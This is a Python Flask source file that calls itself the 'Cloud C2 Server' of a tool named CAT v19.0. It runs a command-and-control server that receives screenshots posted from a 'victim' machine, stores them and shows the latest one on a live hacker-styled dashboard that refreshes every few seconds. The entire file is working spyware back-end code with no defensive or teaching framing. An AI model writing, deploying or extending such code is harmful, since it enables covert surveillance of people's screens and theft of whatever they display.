# main.py - Cloud C2 Server
# CAT v19.0 - Receives screenshots and serves a web dashboard

import os
import base64
import datetime
import json
from flask import Flask, request, render_template_string, send_file
import threading
import time
import io

app = Flask(__name__)

# Configuration
SAVE_FOLDER = "screenshots"
os.makedirs(SAVE_FOLDER, exist_ok=True)

# Store latest screenshot in memory
latest_screenshot = None
last_update = None

# ---------- HTML Dashboard Template ----------
DASHBOARD = """
<!DOCTYPE html>
<html>
<head>
    <title>CAT C2 - Live Screen View</title>
    <style>
        body { 
            background: #0a0a0a; 
            color: #00ff88; 
            font-family: 'Courier New', monospace;
            text-align: center;
            padding: 20px;
        }
        h1 { color: #00ffcc; text-shadow: 0 0 10px #00ffcc; }
        #screenshot {
            max-width: 90%;
            border: 2px solid #00ff88;
            border-radius: 8px;
            box-shadow: 0 0 30px rgba(0,255,136,0.3);
            margin: 20px auto;
        }
        #info {
            color: #888;
            font-size: 14px;
        }
        #refresh {
            background: #00ff88;
            color: #0a0a0a;
            border: none;
            padding: 10px 30px;
            font-size: 18px;
            border-radius: 4px;
            cursor: pointer;
            font-weight: bold;
        }
        #refresh:hover { background: #00cc77; }
        .footer { color: #444; margin-top: 40px; }
        .status { color: #ffaa00; }
    </style>
    <meta http-equiv="refresh" content="3">
</head>
<body>
    <h1>🐱 CAT C2 — LIVE SCREEN</h1>
    <p id="info">Target: <span id="target">Connected</span> | Last update: {{ last_update }}</p>
    <br>
    {% if screenshot %}
        <img id="screenshot" src="data:image/jpeg;base64,{{ screenshot }}" alt="Screen capture">
    {% else %}
        <p class="status">⏳ Waiting for first screenshot...</p>
    {% endif %}
    <br><br>
    <button id="refresh" onclick="location.reload()">🔄 Refresh</button>
    <div class="footer">
        <p>Total captures: {{ count }} | C2 Active</p>
    </div>
</body>
</html>
"""

# ---------- Routes ----------
@app.route('/')
def dashboard():
    """Web dashboard to view the latest screenshot"""
    global latest_screenshot, last_update
    
    # Get all screenshots count
    files = os.listdir(SAVE_FOLDER)
    count = len([f for f in files if f.endswith('.jpg')])
    
    # Get latest screenshot
    screenshot = None
    if latest_screenshot:
        screenshot = latest_screenshot
    
    return render_template_string(
        DASHBOARD,
        screenshot=screenshot,
        target="Connected",
        last_update=last_update or "Never",
        count=count
    )

@app.route('/upload', methods=['POST'])
def upload():
    """Receive screenshot from victim"""
    global latest_screenshot, last_update
    
    # Get the image data
    image_data = request.get_data()
    
    if not image_data:
        return "No data", 400
    
    # Save to file
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S_%f")
    filename = f"{SAVE_FOLDER}/screen_{timestamp}.jpg"
    with open(filename, 'wb') as f:
        f.write(image_data)
    
    # Store in memory (for quick display)
    latest_screenshot = base64.b64encode(image_data).decode('utf-8')
    last_update = datetime.datetime.now().strftime("%H:%M:%S")
    
    print(f"[+] Screenshot saved: {filename} ({len(image_data)} bytes)")
    return "OK", 200

@app.route('/latest.jpg')
def latest_image():
    """Serve the latest screenshot as a raw image"""
    global latest_screenshot
    if not latest_screenshot:
        return "No screenshot", 404
    
    image_data = base64.b64decode(latest_screenshot)
    return send_file(
        io.BytesIO(image_data),
        mimetype='image/jpeg'
    )

@app.route('/files')
def list_files():
    """List all captured screenshots (JSON)"""
    files = os.listdir(SAVE_FOLDER)
    jpg_files = [f for f in files if f.endswith('.jpg')]
    jpg_files.sort(reverse=True)
    return {"screenshots": jpg_files[:100]}

# ---------- Run the server ----------
if __name__ == '__main__':
    print("""
    ██████╗ █████╗ ████████╗
    ██╔════╝██╔══██╗╚══██╔══╝
    ██║     ███████║   ██║
    ██║     ██╔══██║   ██║
    ╚██████╗██║  ██║   ██║
    ╚═════╝╚═╝  ╚═╝   ╚═╝
    
    ☁️ Cloud C2 Server Started
    📡 Listening on port 8080
    🌐 Dashboard: http://localhost:8080/
    📸 Screenshots saved to: screenshots/
    """)
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)